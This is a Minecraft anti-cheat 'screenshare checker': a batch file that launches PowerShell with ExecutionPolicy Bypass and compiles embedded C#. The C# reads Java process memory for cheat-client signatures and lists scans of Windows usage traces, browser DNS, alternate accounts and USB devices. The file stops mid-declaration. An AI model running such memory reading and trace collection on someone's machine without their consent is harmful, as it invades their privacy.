@echo off & setlocal DisableDelayedExpansion & title enjoy & set "MC_SCRIPT=%~f0" & set "MC_ARG1=%~1" & set "MC_ARG2=%~2" & set "MC_ARG3=%~3" & set "MC_ARG4=%~4" & set "MC_ARG5=%~5" & set "MC_ARG6=%~6" & set "MC_ARG7=%~7" & set "MC_ARG8=%~8" & set "MC_ARG9=%~9" & set "MC_RAW_ARGS=%*" & powershell -NoProfile -ExecutionPolicy Bypass -Command "try { & chcp.com 65001 > $null 2>&1 } catch {}; $OutputEncoding=[Console]::OutputEncoding=[Console]::InputEncoding=[System.Text.Encoding]::UTF8; $c=[System.IO.File]::ReadAllText($env:MC_SCRIPT,[System.Text.Encoding]::UTF8); $m='#==='+'PS_ENGINE_START==='; $i=$c.IndexOf($m); if($i -lt 0){Write-Error 'Bootstrap marker not found'; exit 1}; & ([scriptblock]::Create($c.Substring($i+$m.Length)))" & exit /b

#===PS_ENGINE_START===
$ErrorActionPreference = "Stop"
try { $Host.UI.RawUI.WindowTitle = "enjoy" } catch {}

# ============================================================================
#  MC Ultimate SS Checker v2.0 — Embedded C# 5.0 Multi-Module Forensic Engine
#  1) Live JVM Process RAM Scanner (Win32 ReadProcessMemory + Aho-Corasick ASCII/UTF-16LE)
#  2) Loaded DLL / Manual-Mapped PE (MZ in MEM_PRIVATE) / Running Clicker & Injector Detector
#  3) Static Binary JVM .class Bytecode + Mixin + Refmap + AccessWidener + Zone.Identifier
#  4) Resourcepacks (XRay/Hidden), Cheat Configs, Minecraft Logs (latest.log + .log.gz)
#  5) Windows Forensics (UserAssist ROT13, MuiCache, Prefetch, Recent, $Recycle.Bin, Macros, Downloads/Temp)
#  6) Anti-SS / Tampering Checks (Services, Explorer/MC Uptime, Mods Modified After Launch, Defender Exclusions)
# ============================================================================

$csharpCode = @'
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Web.Script.Serialization;
using Microsoft.Win32;

namespace McSsChecker
{
    // ========================================================================
    // Report Data Models
    // ========================================================================
    public class Finding
    {
        public string Id { get; set; }
        public string Category { get; set; } // "cheat", "capability", "obfuscation"
        public string Severity { get; set; } // "high", "medium", "low"
        public string Title { get; set; }
        public string Description { get; set; }
        public string Confidence { get; set; }
        public List<string> Evidence { get; set; }

        public Finding() { Evidence = new List<string>(); }
    }

    public class ModReport
    {
        public string FileName { get; set; }
        public string FilePath { get; set; }
        public long FileSize { get; set; }
        public string LastModified { get; set; }
        public string Sha256 { get; set; }
        public string DownloadSource { get; set; }
        public string ModName { get; set; }
        public string ModId { get; set; }
        public string ModVersion { get; set; }
        public string Loader { get; set; }
        public string Verdict { get; set; } // "forbidden", "suspicious", "clean", "error"
        public string VerdictLabel { get; set; }
        public int CheatCount { get; set; }
        public int CapabilityCount { get; set; }
        public int ObfuscationCount { get; set; }
        public bool PartiallyUnparsed { get; set; }
        public int TotalClasses { get; set; }
        public int ParsedClasses { get; set; }
        public int UnparsedClasses { get; set; }
        public int ObfuscatedClassCount { get; set; }
        public int CustomInvokeDynamicCount { get; set; }
        public int NestedJarCount { get; set; }
        public double ScanTimeMs { get; set; }
        public List<string> MixinTargets { get; set; }
        public List<string> UnparsedReasons { get; set; }
        public List<Finding> Findings { get; set; }
        public string ErrorMessage { get; set; }

        public ModReport()
        {
            MixinTargets = new List<string>();
            UnparsedReasons = new List<string>();
            Findings = new List<Finding>();
        }
    }

    public class RamMatch
    {
        public string Pattern { get; set; }
        public string Label { get; set; }
        public string Group { get; set; } // "client", "combat", "visual", "movement", "exploit", "injector"
        public string Severity { get; set; } // "high", "medium", "low"
        public int HitCount { get; set; }
        public int Pid { get; set; }
        public List<string> Samples { get; set; }
        public List<string> WideSamples { get; set; }
        public List<ulong> SampleAddrs { get; set; }
        public RamMatch()
        {
            Samples = new List<string>();
            WideSamples = new List<string>();
            SampleAddrs = new List<ulong>();
        }
    }

    public class ProcessScanResult
    {
        public int Pid { get; set; }
        public string ProcessName { get; set; }
        public string StartTime { get; set; }
        public string Uptime { get; set; }
        public string CommandLine { get; set; }
        public string DetectedGameDir { get; set; }
        public string DetectedVersion { get; set; }
        public string DetectedUsername { get; set; }
        public double ScannedMb { get; set; }
        public int RegionsScanned { get; set; }
        public int RwxPrivateRegions { get; set; }
        public int UnbackedPeCount { get; set; }
        public double ScanTimeMs { get; set; }
        public string Status { get; set; } // "ok", "access_denied", "error"
        public string StatusNote { get; set; }
        public List<string> JvmFlagsAlerts { get; set; }
        public List<string> ExtraModPaths { get; set; }
        public List<string> SuspiciousDlls { get; set; }
        public List<string> UnbackedPeDetails { get; set; }
        public List<RamMatch> RamMatches { get; set; }

        public ProcessScanResult()
        {
            JvmFlagsAlerts = new List<string>();
            ExtraModPaths = new List<string>();
            SuspiciousDlls = new List<string>();
            UnbackedPeDetails = new List<string>();
            RamMatches = new List<RamMatch>();
        }
    }

    public class ForensicAlert
    {
        public string Source { get; set; }   // "process", "resourcepack", "config", "logs", "userassist", "muicache", "prefetch", "recent", "recycle", "files", "antiss"
        public string Severity { get; set; } // "high", "medium", "low", "info"
        public string Title { get; set; }
        public string Detail { get; set; }
        public string Path { get; set; }
        public string Timestamp { get; set; }
        public List<string> ContextLines { get; set; }
        public ForensicAlert() { ContextLines = new List<string>(); }
    }

    public class TimelineEvent
    {
        public string Timestamp { get; set; }
        public string Source { get; set; }
        public string Action { get; set; }
        public string Target { get; set; }
        public string Severity { get; set; }
    }

    public class AltAccount
    {
        public string Username { get; set; }
        public string Source { get; set; }
        public string LastSeen { get; set; }
    }

    public class UsbDeviceInfo
    {
        public string Name { get; set; }
        public string Serial { get; set; }
        public string Status { get; set; }
    }

    public class FullSsReport
    {
        public string GeneratedAt { get; set; }
        public string Mode { get; set; } // "full", "ram", "static"
        public bool IsAdmin { get; set; }
        public string ComputerName { get; set; }
        public string UserName { get; set; }
        public string OverallVerdict { get; set; } // "forbidden", "suspicious", "clean"
        public int CleaningScore { get; set; }
        public List<string> CleaningReasons { get; set; }
        public int TotalHighAlerts { get; set; }
        public int TotalMediumAlerts { get; set; }
        public int TotalMods { get; set; }
        public int ForbiddenMods { get; set; }
        public int SuspiciousMods { get; set; }
        public int CleanMods { get; set; }
        public double TotalTimeMs { get; set; }
        public List<ProcessScanResult> LiveProcesses { get; set; }
        public List<ForensicAlert> RunningToolsAlerts { get; set; }
        public List<ModReport> Mods { get; set; }
        public List<ForensicAlert> ResourcepackAlerts { get; set; }
        public List<ForensicAlert> ConfigAlerts { get; set; }
        public List<ForensicAlert> LogAlerts { get; set; }
        public List<ForensicAlert> WindowsTraceAlerts { get; set; }
        public List<ForensicAlert> BrowserDnsAlerts { get; set; }
        public List<ForensicAlert> UsnAlerts { get; set; }
        public List<ForensicAlert> AntiSsAlerts { get; set; }
        public List<TimelineEvent> Timeline { get; set; }
        public List<AltAccount> AltAccounts { get; set; }
        public List<UsbDeviceInfo> UsbDevices { get; set; }
        public List<string> ScannedFolders { get; set; }

        public FullSsReport()
        {
            CleaningReasons = new List<string>();
            LiveProcesses = new List<ProcessScanResult>();
            RunningToolsAlerts = new List<ForensicAlert>();
            Mods = new List<ModReport>();
            ResourcepackAlerts = new List<ForensicAlert>();
            ConfigAlerts = new List<ForensicAlert>();
            LogAlerts = new List<ForensicAlert>();
            WindowsTraceAlerts = new List<ForensicAlert>();
            BrowserDnsAlerts = new List<ForensicAlert>();
            UsnAlerts = new List<ForensicAlert>();
            AntiSsAlerts = new List<ForensicAlert>();
            Timeline = new List<TimelineEvent>();
            AltAccounts = new List<AltAccount>();
            UsbDevices = new List<UsbDeviceInfo>();
            ScannedFolders = new List<string>();
        }
    }

    // ========================================================================
    // Remote GitHub Signature & Domain Database (with Local & Offline Fallback)
    // Source: https://github.com/j5nya/enjoy/tree/main/db
    // ========================================================================
    public class SigDef
    {
        public string Pattern;       // lowercase ASCII
        public string Label;         // Russian display title
        public string Group;         // "client", "combat", "visual", "movement", "exploit", "injector"
        public string Severity;      // "high", "medium", "low"
        public bool RequireBoundary; // require non-letter boundary around pattern
        public bool RamScan;         // include in live JVM RAM Aho-Corasick scan
        public bool DiskScan;        // include in filenames/logs/registry/recent scan
    }

    public static class SignatureDatabase
    {
        public const string RemoteSigUrl = "https://raw.githubusercontent.com/j5nya/enjoy/refs/heads/main/db/signatures.tsv";
        public const string RemoteSigMirror = "https://cdn.jsdelivr.net/gh/j5nya/enjoy@main/db/signatures.tsv";
        public const string RemoteDomUrl = "https://raw.githubusercontent.com/j5nya/enjoy/refs/heads/main/db/domains.txt";
        public const string RemoteDomMirror = "https://cdn.jsdelivr.net/gh/j5nya/enjoy@main/db/domains.txt";

        private static List<SigDef> _all;
        private static string[] _domains;
        private static string _sourceTag = "offline";

        public static string SourceTag
        {
            get
            {
                if (_all == null) _all = LoadSignatures();
                return _sourceTag;
            }
        }

        public static List<SigDef> All
        {
            get
            {
                if (_all == null) _all = LoadSignatures();
                return _all;
            }
        }

        public static string[] CheatDomains
        {
            get
            {
                if (_domains == null) _domains = LoadDomains();
                return _domains;
            }
        }

        private static string FetchRemoteText(string url, int timeoutMs)
        {
            try
            {
                System.Net.ServicePointManager.SecurityProtocol = (System.Net.SecurityProtocolType)3072 | (System.Net.SecurityProtocolType)768;
                System.Net.HttpWebRequest req = (System.Net.HttpWebRequest)System.Net.WebRequest.Create(url);
                req.Method = "GET";
                req.Timeout = timeoutMs;
                req.ReadWriteTimeout = timeoutMs;
                req.UserAgent = "enjoy-ss-checker";
                req.CachePolicy = new System.Net.Cache.RequestCachePolicy(System.Net.Cache.RequestCacheLevel.NoCacheNoStore);
                using (System.Net.WebResponse resp = req.GetResponse())
                using (Stream st = resp.GetResponseStream())
                using (StreamReader sr = new StreamReader(st, Encoding.UTF8))
                {
                    return sr.ReadToEnd();
                }
            }
            catch { return null; }
        }

        private static string ReadLocalDbFile(string fileName)
        {
            try
            {
                string scriptPath = Environment.GetEnvironmentVariable("MC_SCRIPT");
                if (!string.IsNullOrEmpty(scriptPath))
                {
                    string dir = Path.GetDirectoryName(scriptPath);
                    if (!string.IsNullOrEmpty(dir))
                    {
                        string p = Path.Combine(Path.Combine(dir, "db"), fileName);
                        if (File.Exists(p)) return File.ReadAllText(p, Encoding.UTF8);
                    }
                }
                string cwdPath = Path.Combine(Path.Combine(Environment.CurrentDirectory, "db"), fileName);
                if (File.Exists(cwdPath)) return File.ReadAllText(cwdPath, Encoding.UTF8);
            }
            catch { }
            return null;
        }

        private static void Add(List<SigDef> list, HashSet<string> seen, string pat, string label, string group, string sev, bool boundary, bool ram, bool disk)
        {
            if (string.IsNullOrEmpty(pat)) return;
            string norm = pat.Trim().ToLowerInvariant();
            if (norm.Length < 2 || !seen.Add(norm)) return;
            SigDef s = new SigDef();
            s.Pattern = norm;
            s.Label = label.Trim();
            s.Group = group.Trim().ToLowerInvariant();
            s.Severity = sev.Trim().ToLowerInvariant();
            s.RequireBoundary = boundary;
            s.RamScan = ram;
            s.DiskScan = disk;
            list.Add(s);
        }

        private static List<SigDef> ParseSignaturesText(string text)
        {
            List<SigDef> list = new List<SigDef>();
            HashSet<string> seen = new HashSet<string>(StringComparer.Ordinal);
            if (string.IsNullOrEmpty(text)) return list;

            string[] lines = text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
            for (int i = 0; i < lines.Length; i++)
            {
                string ln = lines[i].Trim();
                if (ln.Length == 0 || ln[0] == '#') continue;
                string[] p = ln.Split('|');
                if (p.Length < 7) continue;
                bool b = p[4].Trim() == "1" || p[4].Trim().Equals("true", StringComparison.OrdinalIgnoreCase);
                bool r = p[5].Trim() == "1" || p[5].Trim().Equals("true", StringComparison.OrdinalIgnoreCase);
                bool d = p[6].Trim() == "1" || p[6].Trim().Equals("true", StringComparison.OrdinalIgnoreCase);
                Add(list, seen, p[0], p[1], p[2], p[3], b, r, d);
            }
            return list;
        }

        private static List<SigDef> LoadSignatures()
        {
            if (Environment.GetEnvironmentVariable("ENJOY_LOCAL_DB") == "1")
            {
                string localFirst = ReadLocalDbFile("signatures.tsv");
                if (!string.IsNullOrEmpty(localFirst))
                {
                    List<SigDef> parsedLocal = ParseSignaturesText(localFirst);
                    if (parsedLocal.Count >= 20) { _sourceTag = "local"; return parsedLocal; }
                }
            }
            // 1. Live GitHub raw DB (+ jsDelivr mirror if raw.githubusercontent.com is blocked/throttled)
            string remote = FetchRemoteText(RemoteSigUrl, 3500) ?? FetchRemoteText(RemoteSigMirror, 3500);
            if (!string.IsNullOrEmpty(remote))
            {
                List<SigDef> parsed = ParseSignaturesText(remote);
                if (parsed.Count >= 20) { _sourceTag = "github"; return parsed; }
            }

            // 2. Local db\signatures.tsv next to enjoy.bat
            string local = ReadLocalDbFile("signatures.tsv");
            if (!string.IsNullOrEmpty(local))
            {
                List<SigDef> parsed = ParseSignaturesText(local);
                if (parsed.Count >= 20) { _sourceTag = "local"; return parsed; }
            }

            // 3. Minimal built-in offline core fallback (so standalone enjoy.bat works even without internet)
            _sourceTag = "offline";
            List<SigDef> l = new List<SigDef>();
            HashSet<string> seen = new HashSet<string>(StringComparer.Ordinal);
            string[] core = new string[]
            {
                "nursultan|Чит-клиент Nursultan|client|high|0|1|1",
                "celestialclient|Чит-клиент Celestial|client|high|0|1|1",
                "expensiveclient|Чит-клиент Expensive|client|high|0|1|1",
                "systemdlc|Чит-клиент SystemDLC|client|high|0|1|1",
                "systemloader|Чит-лоадер System Loader|client|high|0|0|1",
                "liminar|Чит-клиент Liminar Ghost|client|high|1|1|1",
                "liminarghost|Чит-клиент Liminar Ghost|client|high|0|1|1",
                "mhub|Чит-клиент MHub|client|high|1|1|1",
                "nightdlc|Чит-клиент NightDLC|client|high|0|1|1",
                "catlavan|Чит-клиент Catlavan|client|high|0|1|1",
                "evaware|Чит-клиент EvaWare|client|high|0|1|1",
                "zenithdlc|Чит-клиент ZenithDLC|client|high|0|1|1",
                "doomsdayclient|Чит-клиент Doomsday|client|high|0|1|1",
                "vape.gg|Чит-клиент Vape|client|high|0|1|1",
                "slinky.gg|Чит-клиент Slinky|client|high|0|1|1",
                "wurstclient|Чит-клиент Wurst|client|high|0|1|1",
                "meteorclient|Чит-клиент Meteor|client|high|0|1|1",
                "liquidbounce|Чит-клиент LiquidBounce|client|high|0|1|1",
                "baritone|Чит-бот Baritone|client|high|1|1|1",
                "killaura|Модуль KillAura|combat|high|1|1|1",
                "hitaura|Модуль HitAura|combat|high|1|1|1",
                "attackaura|Модуль AttackAura|combat|high|1|1|1",
                "triggerbot|Модуль TriggerBot|combat|high|1|1|1",
                "autocrystal|Модуль AutoCrystal|combat|high|1|1|1",
                "autototem|Модуль AutoTotem|combat|high|1|1|1",
                "targethud|Элемент чита TargetHUD|visual|high|1|1|1",
                "targetesp|Модуль TargetESP|visual|high|1|1|1",
                "clickgui|Меню чита ClickGUI|injector|high|1|1|1",
                "modulemanager|Класс чита ModuleManager|injector|high|1|1|0",
                "functionregistry|База пасты FunctionRegistry|injector|high|1|1|0",
                "autoclicker|Модуль/программа AutoClicker|injector|high|1|1|1",
                "cheatengine|Инструмент Cheat Engine|injector|high|0|1|1",
                "extremeinjector|Инжектор Extreme Injector|injector|high|0|1|1"
            };
            for (int i = 0; i < core.Length; i++)
            {
                string[] p = core[i].Split('|');
                Add(l, seen, p[0], p[1], p[2], p[3], p[4] == "1", p[5] == "1", p[6] == "1");
            }
            return l;
        }

        private static string[] LoadDomains()
        {
            string raw = (Environment.GetEnvironmentVariable("ENJOY_LOCAL_DB") == "1") ? ReadLocalDbFile("domains.txt") : null;
            if (string.IsNullOrEmpty(raw)) raw = FetchRemoteText(RemoteDomUrl, 3000) ?? FetchRemoteText(RemoteDomMirror, 3000);
            if (string.IsNullOrEmpty(raw)) raw = ReadLocalDbFile("domains.txt");
            if (!string.IsNullOrEmpty(raw))
            {
                List<string> doms = new List<string>();
                HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                foreach (string line in raw.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                {
                    string t = line.Trim().ToLowerInvariant();
                    if (t.Length < 3 || t[0] == '#') continue;
                    if (seen.Add(t)) doms.Add(t);
                }
                if (doms.Count >= 5) return doms.ToArray();
            }
            return new string[]
            {
                "yougame.biz", "blast.hk", "nursultan.fun", "celestialclient", "expensive.su",
                "vape.gg", "slinky.gg", "doomsdayclient", "systemdlc", "systemdlc.com",
                "nightdlc", "catlavan", "rockstar.moscow", "evaware", "zenithdlc", "unknowncheats.me"
            };
        }
    }

    // ========================================================================
    // High-Speed Case-Insensitive Aho-Corasick Automaton (ASCII + UTF-16LE)
    // ========================================================================
    public class AhoCorasick
    {
        private readonly List<int[]> _next;
        private readonly List<int> _fail;
        private readonly List<List<int>> _out;
        private readonly List<SigDef> _patterns;

        public AhoCorasick(List<SigDef> patterns)
        {
            _patterns = patterns;
            _next = new List<int[]>();
            _fail = new List<int>();
            _out = new List<List<int>>();
            NewNode();

            for (int pIdx = 0; pIdx < patterns.Count; pIdx++)
            {
                string pat = patterns[pIdx].Pattern;
                if (string.IsNullOrEmpty(pat)) continue;
                int st = 0;
                for (int i = 0; i < pat.Length; i++)
                {
                    int ch = pat[i];
                    if (ch >= 128) { st = -1; break; }
                    if (ch >= 'A' && ch <= 'Z') ch += 32;
                    int nx = _next[st][ch];
                    if (nx == 0)
                    {
                        nx = NewNode();
                        _next[st][ch] = nx;
                    }
                    st = nx;
                }
                if (st > 0) _out[st].Add(pIdx);
            }

            // Build failure links via BFS
            Queue<int> q = new Queue<int>();
            for (int c = 0; c < 128; c++)
            {
                int nx = _next[0][c];
                if (nx != 0)
                {
                    _fail[nx] = 0;
                    q.Enqueue(nx);
                }
            }
            while (q.Count > 0)
            {
                int u = q.Dequeue();
                int[] row = _next[u];
                for (int c = 0; c < 128; c++)
                {
                    int v = row[c];
                    if (v != 0)
                    {
                        int f = _fail[u];
                        _fail[v] = _next[f][c];
                        if (_out[_fail[v]].Count > 0)
                            _out[v].AddRange(_out[_fail[v]]);
                        q.Enqueue(v);
                    }
                    else
                    {
                        row[c] = _next[_fail[u]][c];
                    }
                }
            }
        }

        private int NewNode()
        {
            _next.Add(new int[128]);
            _fail.Add(0);
            _out.Add(new List<int>());
            return _next.Count - 1;
        }

        private static bool IsAsciiWordChar(byte b)
        {
            return (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '_';
        }

        public void ScanAsciiBuffer(byte[] buf, int len, ulong baseAddr, string regionTag, Dictionary<string, RamMatch> hits)
        {
            int st = 0;
            for (int i = 0; i < len; i++)
            {
                byte b = buf[i];
                if (b < 128)
                {
                    int c = (b >= 'A' && b <= 'Z') ? (b + 32) : b;
                    st = _next[st][c];
                    List<int> outs = _out[st];
                    if (outs.Count > 0)
                    {
                        for (int k = 0; k < outs.Count; k++)
                        {
                            SigDef sig = _patterns[outs[k]];
                            int patLen = sig.Pattern.Length;
                            int startPos = i - patLen + 1;
                            if (sig.RequireBoundary)
                            {
                                if (startPos > 0 && IsAsciiWordChar(buf[startPos - 1])) continue;
                                if (i + 1 < len && IsAsciiWordChar(buf[i + 1])) continue;
                            }
                            string ctx = ExtractAsciiContext(buf, len, startPos, patLen);
                            if (IsBenignRamContext(ctx, sig.Pattern)) continue;
                            string wide = (hits.ContainsKey(sig.Pattern) && hits[sig.Pattern].Samples.Count >= 6) ? null : ExtractWideAsciiContext(buf, len, startPos, patLen);
                            RecordHit(hits, sig, ctx, wide, baseAddr + (ulong)startPos, regionTag, "ASCII");
                        }
                    }
                }
                else
                {
                    st = 0;
                }
            }
        }

        public void ScanUtf16LeBuffer(byte[] buf, int len, ulong baseAddr, string regionTag, Dictionary<string, RamMatch> hits)
        {
            // Scan both even (0) and odd (1) 2-byte alignments
            for (int align = 0; align < 2; align++)
            {
                int st = 0;
                for (int i = align; i + 1 < len; i += 2)
                {
                    byte lo = buf[i];
                    byte hi = buf[i + 1];
                    if (hi == 0 && lo < 128 && lo >= 32)
                    {
                        int c = (lo >= 'A' && lo <= 'Z') ? (lo + 32) : lo;
                        st = _next[st][c];
                        List<int> outs = _out[st];
                        if (outs.Count > 0)
                        {
                            for (int k = 0; k < outs.Count; k++)
                            {
                                SigDef sig = _patterns[outs[k]];
                                int patLen = sig.Pattern.Length;
                                int startPos = i - (patLen - 1) * 2;
                                if (sig.RequireBoundary)
                                {
                                    if (startPos >= 2 && buf[startPos - 1] == 0 && IsAsciiWordChar(buf[startPos - 2])) continue;
                                    if (i + 3 < len && buf[i + 3] == 0 && IsAsciiWordChar(buf[i + 2])) continue;
                                }
                                string ctx = ExtractUtf16Context(buf, len, startPos, patLen);
                                if (IsBenignRamContext(ctx, sig.Pattern)) continue;
                                string wide = (hits.ContainsKey(sig.Pattern) && hits[sig.Pattern].Samples.Count >= 6) ? null : ExtractWideUtf16Context(buf, len, startPos, patLen);
                                RecordHit(hits, sig, ctx, wide, baseAddr + (ulong)startPos, regionTag, "UTF16");
                            }
                        }
                    }
                    else
                    {
                        st = 0;
                    }
                }
            }
        }

        private static string ExtractAsciiContext(byte[] buf, int len, int start, int patLen)
        {
            int from = Math.Max(0, start - 56);
            int to = Math.Min(len, start + patLen + 48);
            StringBuilder sb = new StringBuilder(to - from);
            for (int i = from; i < to; i++)
            {
                byte b = buf[i];
                if (b >= 32 && b <= 126) sb.Append((char)b);
                else if (i >= start && i < start + patLen) sb.Append('?');
                else if (sb.Length > 0 && sb[sb.Length - 1] != ' ') sb.Append(' ');
            }
            return sb.ToString().Trim();
        }

        private static string ExtractUtf16Context(byte[] buf, int len, int start, int patLen)
        {
            int from = Math.Max(0, start - 112);
            if ((from & 1) != (start & 1)) from++;
            int to = Math.Min(len - 1, start + patLen * 2 + 96);
            StringBuilder sb = new StringBuilder();
            for (int i = from; i + 1 < to; i += 2)
            {
                if (buf[i + 1] == 0 && buf[i] >= 32 && buf[i] <= 126) sb.Append((char)buf[i]);
                else if (sb.Length > 0 && sb[sb.Length - 1] != ' ') sb.Append(' ');
            }
            return sb.ToString().Trim();
        }

        private static bool IsBenignRamContext(string ctx, string pat)
        {
            if (string.IsNullOrEmpty(ctx)) return true;
            string low = ctx.ToLowerInvariant();
            // Skip vanilla Minecraft localization/debug/chat/player-profile & JDK/Guava/ICU/Windows runtime strings
            if (low.Contains("debug.show_hitboxes") || low.Contains("show_hitboxes") || low.Contains("f3+b") || low.Contains("chat.type.") ||
                low.Contains("[chat]") || low.Contains("item.minecraft.") ||
                low.Contains("block.minecraft.") || low.Contains("entity.minecraft.") ||
                low.Contains("advancements.") || low.Contains("mc_checker") || low.Contains("enjoy.bat") || low.Contains("enjoy_report") ||
                low.Contains("mcss") || low.Contains("signaturedatabase") ||
                low.Contains("ext-ms-win-") ||
                low.Contains("gameprofile") || low.Contains("textures.minecraft.net") ||
                low.Contains("setting user:") || low.Contains("--username") ||
                low.Contains("finalizablereferencequeue") || low.Contains("com/google/common") ||
                low.Contains("mffunctionregistry") || low.Contains("com/ibm/icu") ||
                low.Contains("starttimerhack") || low.Contains("preliminarysurfacelevel") ||
                low.Contains("damage_type/no_knockback") || low.Contains("minecraft:no_knockback") ||
                low.Contains("commandfunctionmanager") || low.Contains("serverfunctionmanager") ||
                low.Contains("item_elytra_flying") || low.Contains("no_clip_flag") ||
                low.Contains("getjumpboostvelocitymodifier") || low.Contains("ishardcore"))
                return true;
            if (pat == "freecam" && (low.Contains("de/maxhenkel/voicechat") || low.Contains("de.maxhenkel.voicechat") ||
                                     low.Contains("voicechat/integration/freecam") || low.Contains("voicechat.integration.freecam") ||
                                     low.Contains("freecam_mode") || low.Contains("freecam mods") || low.Contains("listening to other players")))
                return true;
            if (pat == "baritone" && (low.Contains("baritone sax") || low.Contains("tenor sax") || low.Contains("alto sax") || low.Contains("english horn")))
                return true;
            if (pat == "hclip" && (low.Contains("awt/rectangle") || low.Contains("temprect") || low.Contains("sun/java2d")))
                return true;
            if (pat == "rotationmanager" && (low.Contains("ntuser") || low.Contains("ext-ms-win")))
                return true;
            if (pat == "tracers" && (low.Contains("stacktrace") || low.Contains("raytrace") || low.Contains("initializing tracers") || low.Contains("winrt")))
                return true;
            if (pat == "deadcode" && (low.Contains("patchdeadcode") || low.Contains("classhierarchyresolver") || low.Contains("jdk/internal") || low.Contains("deadcode exist") || low.Contains("should be reachable")))
                return true;
            if (pat == "criticals" && (low.Contains("subtitles.") || low.Contains("sound.") || low.Contains(".attack.crit") || low.Contains("diacritical") || low.Contains("criticals.")))
                return true;
            if (pat == "scaffold" && (low.Contains("scaffolding") || low.Contains("block/scaffold") || low.Contains("item/scaffold") || low.Contains(".ogg") || low.Contains("sound")))
                return true;
            if (pat == "longjump" && (low.Contains("longjumptask") || low.Contains("longjumpu")))
                return true;
            if (pat == "backtrack" && (low.Contains("regex") || low.Contains("pattern") || low.Contains("antlr") || low.Contains("parser")))
                return true;
            if (pat == "lagrange" && (low.Contains("interpolat") || low.Contains("polynom") || low.Contains("math")))
                return true;
            return false;
        }

        private static string ExtractWideAsciiContext(byte[] buf, int len, int start, int patLen)
        {
            int from = Math.Max(0, start - 260);
            int to = Math.Min(len, start + patLen + 260);
            StringBuilder sb = new StringBuilder(to - from + 16);
            int run = 0;
            for (int i = from; i < to; i++)
            {
                if (i == start) sb.Append(" <<< ");
                byte b = buf[i];
                if (b >= 32 && b <= 126) { sb.Append((char)b); run++; }
                else
                {
                    if (run > 0) { sb.Append('\n'); run = 0; }
                }
                if (i == start + patLen - 1) sb.Append(" >>> ");
            }
            return sb.ToString().Trim();
        }

        private static string ExtractWideUtf16Context(byte[] buf, int len, int start, int patLen)
        {
            int from = Math.Max(0, start - 520);
            if ((from & 1) != (start & 1)) from++;
            int to = Math.Min(len - 1, start + patLen * 2 + 520);
            StringBuilder sb = new StringBuilder();
            int run = 0;
            for (int i = from; i + 1 < to; i += 2)
            {
                if (i == start) sb.Append(" <<< ");
                if (buf[i + 1] == 0 && buf[i] >= 32 && buf[i] <= 126) { sb.Append((char)buf[i]); run++; }
                else
                {
                    if (run > 0) { sb.Append('\n'); run = 0; }
                }
                if (i == start + (patLen - 1) * 2) sb.Append(" >>> ");
            }
            return sb.ToString().Trim();
        }

        private static void RecordHit(Dictionary<string, RamMatch> hits, SigDef sig, string ctx, string wideCtx, ulong addr, string regionTag, string enc)
        {
            string key = sig.Pattern;
            RamMatch rm;
            if (!hits.TryGetValue(key, out rm))
            {
                rm = new RamMatch();
                rm.Pattern = sig.Pattern;
                rm.Label = sig.Label;
                rm.Group = sig.Group;
                rm.Severity = sig.Severity;
                hits[key] = rm;
            }
            rm.HitCount++;
            if (rm.Samples.Count < 6)
            {
                string sample = string.Format("[0x{0:X} | {1} | {2}] {3}", addr, regionTag, enc, ctx);
                // Avoid duplicate identical context strings
                bool dup = false;
                for (int i = 0; i < rm.Samples.Count; i++)
                {
                    if (rm.Samples[i].EndsWith("] " + ctx)) { dup = true; break; }
                }
                if (!dup)
                {
                    rm.Samples.Add(sample);
                    rm.SampleAddrs.Add(addr);
                    rm.WideSamples.Add(string.IsNullOrEmpty(wideCtx) ? sample : string.Format("[0x{0:X} | {1} | {2}]\n{3}", addr, regionTag, enc, wideCtx));
                }
            }
        }
    }

    // ========================================================================
    // Win32 Live Process Memory, DLL & Manual-Mapped PE Scanner
    // ========================================================================
    public static class LiveMemoryScanner
    {
        private const uint PROCESS_QUERY_INFORMATION = 0x0400;
        private const uint PROCESS_VM_READ = 0x0010;
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_PRIVATE = 0x20000;
        private const uint MEM_MAPPED = 0x40000;
        private const uint PAGE_NOACCESS = 0x01;
        private const uint PAGE_GUARD = 0x100;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint PAGE_EXECUTE_WRITECOPY = 0x80;

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORY_BASIC_INFORMATION
        {
            public IntPtr BaseAddress;
            public IntPtr AllocationBase;
            public uint AllocationProtect;
            public IntPtr RegionSize;
            public uint State;
            public uint Protect;
            public uint Type;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, IntPtr nSize, out IntPtr lpNumberOfBytesRead);

        private delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern bool EnumWindows(EnumWindowsProc lpEnumFunc, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern bool IsWindowVisible(IntPtr hWnd);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int GetWindowText(IntPtr hWnd, StringBuilder lpString, int nMaxCount);

        [DllImport("user32.dll")]
        private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint lpdwProcessId);

        [DllImport("user32.dll")]
        private static extern bool GetWindowDisplayAffinity(IntPtr hWnd, out uint dwAffinity);

        [DllImport("user32.dll", EntryPoint = "GetWindowLong")]
        private static extern int GetWindowLong32(IntPtr hWnd, int nIndex);

        private const int GWL_EXSTYLE = -20;
